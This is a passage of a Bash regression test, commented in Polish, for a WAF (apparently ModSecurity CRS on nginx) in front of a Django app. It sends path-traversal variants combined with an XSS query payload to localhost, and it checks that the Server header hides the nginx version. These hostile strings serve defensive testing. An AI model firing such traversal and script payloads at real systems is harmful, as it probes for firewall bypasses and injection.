# innego — blokade plikow ukrytych po normalizacji).
#
# KONTROLE: `a..b` w nazwie segmentu i `..` w query stringu NIE moga dostac
# 400 (legalne adresy), a sam payload bez `..` ma byc dalej blokowany — inaczej
# 400 ponizej moglby pochodzic z czegos innego niz nasza zapora.
XSS_Q='q=%3Cscript%3Ealert(1)%3C/script%3E'
PRZYPADKI_KROPKI=(
  "400|grafana/../ (wyjatek 10006)|/grafana/../bpp/szukaj/?$XSS_Q"
  "400|umami/../ (wyjatek 10006)|/umami/../bpp/szukaj/?$XSS_Q"
  "400|mailpit/../ (wyjatek 10006)|/mailpit/../bpp/szukaj/?$XSS_Q"
  "400|grafana/%2e%2e/ (kodowane kropki)|/grafana/%2e%2e/bpp/szukaj/?$XSS_Q"
  "400|grafana/..%2F (kodowany ukosnik)|/grafana/..%2Fbpp/szukaj/?$XSS_Q"
  "400|grafana/%2E%2E%2f (wielkosc liter)|/grafana/%2E%2E%2fbpp/szukaj/?$XSS_Q"
  "400|admin/a/b/../../../ (wyjatek 10009)|/admin/a/b/../../../bpp/szukaj/?$XSS_Q"
  "400|admin/dbtemplates/../../ (wyjatek 10002)|/admin/dbtemplates/../../bpp/szukaj/?$XSS_Q"
  "400|bpp/zapytanie/../ (wyjatek 10003)|/bpp/zapytanie/../szukaj/?$XSS_Q"
  "400|%5c..%5c (backslash)|/bpp/%5c..%5cszukaj/"
  "400|.. na koncu sciezki|/bpp/szukaj/.."
  "BLOK|kontrola: ten sam payload bez ..|/bpp/szukaj/?$XSS_Q"
  "301|/grafana bez ukosnika nie idzie do Django|/grafana"
  "301|/grafana bez ukosnika z ladunkiem: tez tylko 301|/grafana?$XSS_Q"
  "200|kontrola: a..b w segmencie|/bpp/rekord/a..b/"
  "200|kontrola: .. tylko w query stringu|/bpp/szukaj/?strona=.."
)
echo
printf "%-6s %-46s %s\n" "WYNIK" "SEGMENT .. W SUROWEJ SCIEZCE" "SZCZEGOLY"
printf -- '----------------------------------------------------------------------------------\n'
for wpis in "${PRZYPADKI_KROPKI[@]}"; do
    IFS='|' read -r oczek opis sciezka <<< "$wpis"
    LACZNIE=$((LACZNIE + 1))
    kod=$(curl -sk --http1.1 --path-as-is -o /dev/null -w '%{http_code}' --max-time 8 \
        --resolve "$HOST_NAME:$PORT:127.0.0.1" \
        "https://$HOST_NAME:$PORT$sciezka" 2>/dev/null)
    rc=$?
    if [ "$rc" -eq 52 ] || [ "$rc" -eq 56 ] || [ "$rc" -eq 92 ]; then
        faktyczny="BLOK"
    elif [ "$rc" -ne 0 ]; then
        faktyczny="BLAD(curl $rc)"
    else
        faktyczny="$kod"
    fi
    if [ "$faktyczny" = "$oczek" ]; then
        printf "  \033[32mOK\033[0m   %-46s %s\n" "$opis" "$faktyczny"
    else
        printf "  \033[31mFAIL\033[0m %-46s oczekiwano %s, jest %s\n" "$opis" "$oczek" "$faktyczny"
        BLEDY=$((BLEDY + 1))
    fi
done

# Naglowek `Server` nie moze niesc numeru wersji (server_tokens off).
#
# Ta asercja istnieje, bo wlasnosc jest KRUCHA W NIEOCZYWISTY SPOSOB: obraz CRS
# ma `SERVER_TOKENS=off`, ale dyrektywa czytajaca te zmienna siedzi w JEGO
# szablonie conf.d/default.conf.template — ktory my nadpisujemy wlasnym. Wersja
# wyciekala wiec mimo poprawnego ustawienia w obrazie, a jedynym objawem byl
# naglowek, ktorego nikt nie ogladal. Bez tego testu identyczna regresja wroci
# przy kazdym wiekszym przepisaniu default.conf.template.
echo
printf "%-6s %-46s %s\n" "WYNIK" "FINGERPRINT SERWERA" "SZCZEGOLY"
printf -- '----------------------------------------------------------------------------------\n'
LACZNIE=$((LACZNIE + 1))
naglowek_server=$(curl -skI --http1.1 --max-time 8 --resolve "$HOST_NAME:$PORT:127.0.0.1" \
    "https://$HOST_NAME:$PORT/healthz" 2>/dev/null | grep -i '^server:' | tr -d '\r')
if [ -z "$naglowek_server" ]; then
    printf "  \033[31mFAIL\033[0m %-46s %s\n" \
        "brak naglowka Server w odpowiedzi" "nie udalo sie odczytac naglowkow"
    BLEDY=$((BLEDY + 1))
elif printf '%s' "$naglowek_server" | grep -q '[0-9]'; then
    printf "  \033[31mFAIL\033[0m %-46s %s\n" \
        "wersja nginksa wycieka w naglowku Server" "$naglowek_server"
    BLEDY=$((BLEDY + 1))
else
    printf "  \033[32mOK\033[0m   %-46s %s\n" \
        "Server bez numeru wersji (server_tokens off)" "$naglowek_server"
fi

echo
if [ "$BLEDY" -eq 0 ]; then
    echo "Wszystkie $LACZNIE przypadkow zgodnie z oczekiwaniem."
else
    echo "NIEZGODNOSCI: $BLEDY z $LACZNIE."
    echo
    echo "Trafienia regul CRS z tego przebiegu:"
    docker logs "$FRONT" 2>&1 | grep -o '"ruleId":"[0-9]*"' | sort | uniq -c | sort -rn | head -10
fi
exit "$BLEDY"
